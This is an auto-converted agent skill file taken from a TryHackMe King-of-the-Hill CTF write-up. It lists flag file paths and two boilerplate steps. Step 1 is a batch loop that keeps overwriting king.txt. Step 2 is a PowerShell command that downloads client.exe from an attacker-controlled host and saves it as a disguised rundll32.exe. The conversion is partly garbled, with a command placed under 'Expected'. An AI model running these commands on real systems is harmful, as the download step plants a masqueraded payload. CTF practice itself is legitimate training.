---
id: challenge-h1-medium-koth-guide-2ec0de
name: H1: Medium KOTH Guide
description: C:\Users\achilles\Desktop\flag.txt C:\Users\agamemnon\Desktop\flag.txt C:\Users\hector\Desktop\flag.txt C:\Users\helen\Desktop\flag.txt C:\Users\patrocles\Desktop\flag.txt
category: misc
triggers: [h1 medium koth guide, general, tryhackme, medium, koth, guide]
tools: [file, docker]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-f7928a30b556
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec]
---
# H1: Medium KOTH Guide

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-f7928a30b556.json` (`TECH-B1EAAC4DE9D34843`)
**Source validation:** `imported`

## When to use

- H1: Medium KOTH Guide
- general
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: :loop attrib -r -a -h -s c:\king.txt echo Aquinas > c:\king.txt goto loop

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/client.exe','c:\users\administrator\music\rundll32.exe')" attrib +r king.txt

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
